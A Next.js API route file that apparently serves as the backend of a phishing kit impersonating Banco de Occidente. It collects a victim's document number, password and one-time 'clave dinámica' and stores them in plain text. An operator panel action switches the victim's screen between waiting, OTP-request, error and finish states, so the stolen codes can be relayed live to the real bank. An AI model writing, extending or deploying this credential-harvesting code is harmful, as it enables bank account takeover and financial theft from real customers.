import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type OccidenteFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

declare global {
  // eslint-disable-next-line no-var
  var __occidenteMemoryStore:
    | Map<
        string,
        {
          flowState: OccidenteFlowState;
          details: ReceiptDetailRow[];
          status: string;
        }
      >
    | undefined;
}

if (!globalThis.__occidenteMemoryStore) {
  globalThis.__occidenteMemoryStore = new Map();
}

function getMemoryStore() {
  if (!globalThis.__occidenteMemoryStore) {
    globalThis.__occidenteMemoryStore = new Map();
  }
  return globalThis.__occidenteMemoryStore;
}

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      tipoDocumento?: string;
      user?: string;
      usuario?: string;
      pass?: string;
      password?: string;
      dinamica?: string;
      claveDinamica?: string;
      otp?: string;
      token?: string;
      nextState?: OccidenteFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta o fallback
    if (!targetSessionId) {
      try {
        const lastSessionRes = await dbQuery<{ session_id: string }>(
          `SELECT session_id FROM checkout_sessions
           WHERE method = 'tarjetas'
           ORDER BY created_at DESC
           LIMIT 1`
        );
        targetSessionId = lastSessionRes.rows[0]?.session_id || "";
      } catch {
        // En caso de fallo o límite de cuota en Neon DB, usar la última sesión en memoria o default
        const keys = Array.from(getMemoryStore().keys());
        targetSessionId = keys[keys.length - 1] || "cs_test_occidente_fallback";
      }
    }

    if (!targetSessionId) {
      targetSessionId = "cs_test_occidente_fallback";
    }

    const memStore = getMemoryStore();
    const currentMem = memStore.get(targetSessionId) || {
      flowState: "WAITING" as OccidenteFlowState,
      details: [],
      status: "PENDING",
    };

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Occidente - Estado Flujo",
          value: nextState,
        },
      ];

      currentMem.flowState = nextState;
      currentMem.details = currentMem.details.filter(
        (d) => d.label !== "Occidente - Estado Flujo"
      );
      currentMem.details.push(...rowsToAdd);

      if (nextState === "FINISH") {
        currentMem.status = "APPROVED";
      }
      memStore.set(targetSessionId, currentMem);

      // Intentar persistir en PostgreSQL si no hay error de cuota
      try {
        await appendSessionDetailsAndEvent(
          targetSessionId,
          rowsToAdd,
          `OCCIDENTE_STATE_${nextState}`,
          `Operador cambió estado Banco de Occidente a: ${nextState}`,
          { nextState, banco: "Banco de Occidente (1e8a4d7b)" }
        );

        if (nextState === "FINISH") {
          await overrideSessionStatusByAdmin(
            targetSessionId,
            "APPROVED",
            "Transacción aprobada tras autenticación completa en Banco de Occidente"
          );
        }
      } catch (dbErr) {
        console.warn("DB persist notice (using memory store fallback):", String(dbErr));
      }

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: nextState,
      });
    }

    // 2. Acción Cliente: Envío de Login (Tipo Doc + Usuario/Documento + Contraseña)
    if (body.action === "login") {
      const tipoDoc = body.tipoDocumento?.trim() || "Cédula de Ciudadanía";
      const userVal = body.user?.trim() || body.usuario?.trim() || "";
      const passVal = body.pass?.trim() || body.password?.trim() || "";

      if (!userVal || !passVal) {
        return NextResponse.json(
          { error: "El documento/usuario y la contraseña son requeridos." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Occidente - Tipo Doc",
          value: tipoDoc,
        },
        {
          label: "Occidente - Documento / Usuario",
          value: userVal,
        },
        {
          label: "Occidente - Contraseña",
          value: passVal,
        },
        {
          label: "Occidente - Estado Flujo",
          value: "WAITING",
        },
      ];

      currentMem.flowState = "WAITING";
      currentMem.details = currentMem.details.filter(
        (d) => !d.label.startsWith("Occidente")
      );
      currentMem.details.push(...rowsToAdd);
      memStore.set(targetSessionId, currentMem);

      // Intentar persistir en PostgreSQL
      try {
        await appendSessionDetailsAndEvent(
          targetSessionId,
          rowsToAdd,
          "OCCIDENTE_LOGIN_SUBMITTED",
          `Cliente envió credenciales de Banco de Occidente (Doc: ${userVal})`,
          { tipoDoc, user: userVal, banco: "Banco de Occidente (1e8a4d7b)" }
        );
      } catch (dbErr) {
        console.warn("DB persist notice (using memory store fallback):", String(dbErr));
      }

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
      });
    }

    // 3. Acción Cliente: Envío de Clave Dinámica / OTP
    if (body.action === "otp") {
      const otpVal =
        body.claveDinamica?.trim() ||
        body.dinamica?.trim() ||
        body.otp?.trim() ||
        body.token?.trim() ||
        "";

      if (!otpVal) {
        return NextResponse.json(
          { error: "La clave dinámica es requerida." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Occidente - Clave Dinámica",
          value: otpVal,
        },
        {
          label: "Occidente - Estado Flujo",
          value: "WAITING",
        },
      ];

      currentMem.flowState = "WAITING";
      currentMem.details = currentMem.details.filter(
        (d) => d.label !== "Occidente - Clave Dinámica" && d.label !== "Occidente - Estado Flujo"
      );
      currentMem.details.push(...rowsToAdd);
      memStore.set(targetSessionId, currentMem);

      // Intentar persistir en PostgreSQL
      try {
        await appendSessionDetailsAndEvent(
          targetSessionId,
          rowsToAdd,
          "OCCIDENTE_OTP_SUBMITTED",
          `Cliente ingresó Clave Dinámica Banco de Occidente: ${otpVal}`,
          { otp: otpVal, banco: "Banco de Occidente (1e8a4d7b)" }
        );
      } catch (dbErr) {
        console.warn("DB persist notice (using memory store fallback):", String(dbErr));
      }

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
      });
    }

    return NextResponse.json(
      { error: "Acción no reconocida." },
      { status: 400 }
    );
  } catch (err: unknown) {
    console.error("Error en POST /api/test/1e8a4d7b:", err);
    return NextResponse.json(
      { error: "Error interno del servidor.", details: String(err) },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    let targetSessionId = searchParams.get("sessionId")?.trim() || "";

    if (!targetSessionId) {
      try {
        const lastSessionRes = await dbQuery<{ session_id: string }>(
          `SELECT session_id FROM checkout_sessions
           WHERE method = 'tarjetas'
           ORDER BY created_at DESC
           LIMIT 1`
        );
        targetSessionId = lastSessionRes.rows[0]?.session_id || "";
      } catch {
        const keys = Array.from(getMemoryStore().keys());
        targetSessionId = keys[keys.length - 1] || "cs_test_occidente_fallback";
      }
    }

    if (!targetSessionId) {
      targetSessionId = "cs_test_occidente_fallback";
    }

    const memStore = getMemoryStore();
    const memRecord = memStore.get(targetSessionId);

    // Intentar leer de base de datos
    try {
      const session = await getSession(targetSessionId);
      if (session) {
        const flowStateRow = session.result?.details?.find(
          (d) => d.label === "Occidente - Estado Flujo"
        );
        const flowState = (flowStateRow?.value as OccidenteFlowState) || memRecord?.flowState || "WAITING";

        return NextResponse.json({
          ok: true,
          sessionId: targetSessionId,
          flowState,
          status: session.status,
          details: session.result?.details || memRecord?.details || [],
        });
      }
    } catch {
      // Usar store en memoria si la DB está degradada por cuota
    }

    return NextResponse.json({
      ok: true,
      sessionId: targetSessionId,
      flowState: memRecord?.flowState || "WAITING",
      status: memRecord?.status || "PENDING",
      details: memRecord?.details || [],
    });
  } catch (err: unknown) {
    console.error("Error en GET /api/test/1e8a4d7b:", err);
    return NextResponse.json(
      { error: "Error interno del servidor.", details: String(err) },
      { status: 500 }
    );
  }
}
